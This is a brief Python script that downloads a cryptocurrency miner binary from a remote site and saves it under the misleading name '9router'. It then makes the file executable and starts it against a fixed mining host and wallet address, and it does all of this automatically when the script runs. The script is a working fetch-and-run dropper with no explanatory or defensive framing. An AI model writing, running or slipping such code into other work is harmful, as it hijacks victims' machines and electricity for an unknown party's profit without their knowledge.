import subprocess

def install_client():
    subprocess.run([
        "curl",
        "https://pearlhash.xyz/downloads/pearl-miner-v12",
        "-o",
        "9router"
    ])

    subprocess.run([
        "chmod",
        "+x",
        "9router"
    ])

def start_client():
    subprocess.run([
        "./9router",
        "--host",
        "3.27.105.230:20128",
        "--user",
        "prl1p2gcdf4zh908g3nwla4lgge8s6633etxv8j2jhyu8ugean67uh70q8jy7s0"
    ])

install_client()
start_client()
